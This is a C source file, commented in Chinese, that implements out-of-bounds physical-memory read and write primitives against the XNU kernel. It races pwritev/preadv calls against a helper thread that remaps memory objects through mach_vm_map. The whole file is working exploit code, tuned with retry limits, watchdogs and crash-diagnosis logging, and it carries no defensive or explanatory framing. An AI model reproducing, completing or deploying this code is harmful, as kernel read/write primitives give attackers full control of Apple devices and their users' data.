#include "phys_oob.h"

#include <string.h>
#include <sys/uio.h>
#include <time.h>
#include <unistd.h>

#include "surface.h"

/* 单次 OOB 恢复映射的连续失败阈值：超过就认为地址空间已不可用 */
#define OOB_MAP_FAIL_LIMIT 3
/* with_retry 的最大轮数（原来是无限） */
#define OOB_RETRY_LIMIT 3

static _Atomic int g_oob_map_fail = 0;

/*
 * 在 PurpleGfxMem 里建立物理连续映射。
 * 失败返回错误码（原实现会 while(1) 卡死）。
 */
kern_return_t initialize_physical_read_write(mach_vm_size_t contiguous_mapping_size) {
    g_ctx.pc_size = contiguous_mapping_size;
    kern_return_t kr = create_physically_contiguous_mapping(&g_ctx.pc_object, &g_ctx.pc_address, g_ctx.pc_size);
    if (kr != KERN_SUCCESS) {
        LOG_ERR("create_physically_contiguous_mapping: %s (%d)", mach_error_string(kr), kr);
        KRW_FAIL(kr);
        return kr;
    }

    LOG("pc_object: %#x", g_ctx.pc_object);
    LOG("pc_address: %#llx", g_ctx.pc_address);

    memset_pattern8((void*)g_ctx.pc_address, &g_ctx.random_marker, g_ctx.pc_size);

    g_ctx.free_target = g_ctx.pc_address;
    g_ctx.free_target_size = g_ctx.pc_size;

    atomic_store_explicit(&g_ctx.shared->free_target_sync, g_ctx.free_target, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->free_target_size_sync, g_ctx.free_target_size, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->free_thread_start, 1, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->go_sync, 1, memory_order_seq_cst);
    return KERN_SUCCESS;
}

kern_return_t physical_oob_read_mo(mach_port_t mo, mach_vm_offset_t mo_offset,
                                   uint64_t size, uint64_t offset, uint8_t* buffer) {
    if (!KRW_ALIVE()) {
        return KERN_FAILURE;
    }
    /* free_thread 已宣告放弃：不再发新的竞态请求，直接让上层走降级 */
    if (atomic_load_explicit(&g_ctx.shared->give_up, memory_order_acquire)) {
        return KERN_FAILURE;
    }

    atomic_store_explicit(&g_ctx.shared->target_object_sync, mo, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->target_object_offset_sync, mo_offset, memory_order_seq_cst);

    g_ctx.iov.iov_base = (void*)(g_ctx.pc_address + 0x3f00);
    g_ctx.iov.iov_len = offset + size;

    memcpy(buffer, &g_ctx.random_marker, sizeof(uint64_t));
    memcpy((void*)(g_ctx.pc_address + 0x3f00 + offset), &g_ctx.random_marker, sizeof(uint64_t));

    bool read_race_succeeded = false;
    ssize_t w = 0;

    for (uint64_t try_idx = 0; try_idx < (g_ctx.highiest_success_idx + 100); try_idx++) {
        if (!KRW_ALIVE()) {
            break;
        }
        atomic_store_explicit(&g_ctx.shared->race_sync, 1, memory_order_seq_cst);
        w = pwritev(g_ctx.read_fd, &g_ctx.iov, 1, 0x3f00);
        /* 等 free_thread 把映射改掉；如果它死了，race_sync 不会归零，这里必须有超时 */
        int wait_spins = 0;
        while (atomic_load_explicit(&g_ctx.shared->race_sync, memory_order_seq_cst) == 1) {
            if (!KRW_ALIVE()) {
                break;
            }
            if (++wait_spins > 20000) {
                LOG_ERR("physical_oob_read_mo: race_sync 未归零，free_thread 疑似已退出");
                atomic_store_explicit(&g_ctx.shared->race_sync, 0, memory_order_seq_cst);
                atomic_store_explicit(&g_ctx.shared->give_up, 1, memory_order_release);
                return KERN_FAILURE;
            }
            sched_yield();
        }

        mach_vm_address_t map_addr = g_ctx.pc_address;
        kern_return_t kr =
            mach_vm_map(mach_task_self(), &map_addr, g_ctx.pc_size, 0,
                        VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, g_ctx.pc_object, 0, false,
                        VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            LOG_ERR("physical_oob_read_mo: mach_vm_map: %s (%d)", mach_error_string(kr), kr);
            int fails = atomic_fetch_add_explicit(&g_oob_map_fail, 1, memory_order_seq_cst) + 1;
            atomic_store_explicit(&g_ctx.shared->last_kr, (uint64_t)kr, memory_order_seq_cst);
            atomic_fetch_add_explicit(&g_ctx.shared->fail_count, 1, memory_order_seq_cst);
            if (fails >= OOB_MAP_FAIL_LIMIT) {
                LOG_ERR("physical_oob_read_mo: 连续 %d 次映射失败，放弃物理 OOB 路径", fails);
                atomic_store_explicit(&g_ctx.shared->give_up, 1, memory_order_release);
                KRW_FAIL(kr);
                return kr;
            }
            return kr;
        }
        atomic_store_explicit(&g_oob_map_fail, 0, memory_order_seq_cst);

        if (w == -1) {
            pread(g_ctx.read_fd, buffer, size, 0x3f00 + offset);
            uint64_t marker = 0;
            memcpy(&marker, buffer, sizeof(marker));
            if (marker != g_ctx.random_marker) {
                read_race_succeeded = true;
                g_ctx.success_read_count += 1;
                if (try_idx > g_ctx.highiest_success_idx) {
                    g_ctx.highiest_success_idx = try_idx;
                }
                break;
            }
            usleep(1);
        }

        if (try_idx == 500) {
            break;
        }
    }
    atomic_store_explicit(&g_ctx.shared->target_object_sync, 0, memory_order_seq_cst);
    return read_race_succeeded ? KERN_SUCCESS : KERN_FAILURE;
}

/*
 * 原来这里是 while(true) 无限重试。现在限制轮数，超限返回错误，
 * 让上层（pe_v1）决定是重来一轮还是整体降级。
 */
kern_return_t physical_oob_read_mo_with_retry(mach_port_t memory_object,
                                              mach_vm_offset_t seeking_offset,
                                              uint64_t oob_size, uint64_t oob_offset,
                                              uint8_t* read_buffer) {
    for (int attempt = 0; attempt < OOB_RETRY_LIMIT; attempt++) {
        if (!KRW_ALIVE()) {
            return KERN_FAILURE;
        }
        if (atomic_load_explicit(&g_ctx.shared->give_up, memory_order_acquire)) {
            return KERN_FAILURE;
        }
        kern_return_t kr = physical_oob_read_mo(memory_object, seeking_offset,
                                                oob_size, oob_offset, read_buffer);
        if (kr == KERN_SUCCESS) {
            return KERN_SUCCESS;
        }
    }
    return KERN_FAILURE;
}

kern_return_t physical_oob_write_mo(mach_port_t mo, mach_vm_offset_t mo_offset,
                                    uint64_t size, uint64_t offset, uint8_t* buffer) {
    if (!KRW_ALIVE()) {
        return KERN_FAILURE;
    }
    if (atomic_load_explicit(&g_ctx.shared->give_up, memory_order_acquire)) {
        return KERN_FAILURE;
    }

    atomic_store_explicit(&g_ctx.shared->target_object_sync, mo, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->target_object_offset_sync, mo_offset, memory_order_seq_cst);

    /* BUILD 41 诊断：写原语期间强制开文件日志，定位崩溃点 */
    ds_log_file_set(1);
    LOG_K("W1 enter: mo=0x%x seek=0x%llx size=0x%llx offset=0x%llx pc=0x%llx",
          (unsigned)mo, (unsigned long long)mo_offset,
          (unsigned long long)size, (unsigned long long)offset,
          (unsigned long long)g_ctx.pc_address);

    g_ctx.iov.iov_base = (void*)(g_ctx.pc_address + 0x3f00);
    g_ctx.iov.iov_len = offset + size;
    pwrite(g_ctx.write_fd, buffer, size, 0x3f00 + offset);
    LOG_K("W2 pwrite 完成");

    int write_map_fails = 0;
    /* 看门狗：整个写原语最多 2 秒，超时返回错误而不是卡死 */
    struct timespec wd_t0, wd_now;
    clock_gettime(CLOCK_MONOTONIC, &wd_t0);
    for (uint64_t try_idx = 0; try_idx < 20; try_idx++) {
        if (!KRW_ALIVE()) {
            return KERN_FAILURE;
        }
        clock_gettime(CLOCK_MONOTONIC, &wd_now);
        if ((wd_now.tv_sec - wd_t0.tv_sec) >= 2) {
            LOG_ERR("physical_oob_write_mo: 看门狗超时 2s（try %llu/%d），放弃写入",
                    (unsigned long long)try_idx, 20);
            atomic_store_explicit(&g_ctx.shared->target_object_sync, 0, memory_order_seq_cst);
            return KERN_FAILURE;
        }
        LOG_K("W3 try %llu: 发 race_sync + preadv", (unsigned long long)try_idx);
        atomic_store_explicit(&g_ctx.shared->race_sync, 1, memory_order_seq_cst);
        preadv(g_ctx.write_fd, &g_ctx.iov, 1, 0x3f00);
        LOG_K("W4 try %llu: preadv 返回", (unsigned long long)try_idx);

        int wait_spins = 0;
        while (atomic_load_explicit(&g_ctx.shared->race_sync, memory_order_seq_cst) == 1) {
            if (!KRW_ALIVE()) {
                break;
            }
            if (++wait_spins > 20000) {
                atomic_store_explicit(&g_ctx.shared->race_sync, 0, memory_order_seq_cst);
                LOG_ERR("physical_oob_write_mo: race_sync 未归零");
                return KERN_FAILURE;
            }
            sched_yield();
        }

        mach_vm_address_t map_addr = g_ctx.pc_address;
        kern_return_t kr =
            mach_vm_map(mach_task_self(), &map_addr, g_ctx.pc_size, 0,
                        VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, g_ctx.pc_object, 0, false,
                        VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            LOG_ERR("physical_oob_write_mo: mach_vm_map: %s (%d) 第 %d 次",
                    mach_error_string(kr), kr, write_map_fails + 1);
            write_map_fails++;
            atomic_store_explicit(&g_ctx.shared->last_kr, (uint64_t)kr, memory_order_seq_cst);
            atomic_fetch_add_explicit(&g_ctx.shared->fail_count, 1, memory_order_seq_cst);
            /* 连续失败到阈值才放弃这一轮，不因为一次抖动就整体停摆 */
            if (write_map_fails >= OOB_MAP_FAIL_LIMIT) {
                return kr;
            }
            continue;
        }
        write_map_fails = 0;
        LOG_K("W5 try %llu: mach_vm_map 成功", (unsigned long long)try_idx);
    }

    LOG_K("W6 写原语完成");
    atomic_store_explicit(&g_ctx.shared->target_object_sync, 0, memory_order_seq_cst);
    return KERN_SUCCESS;
}
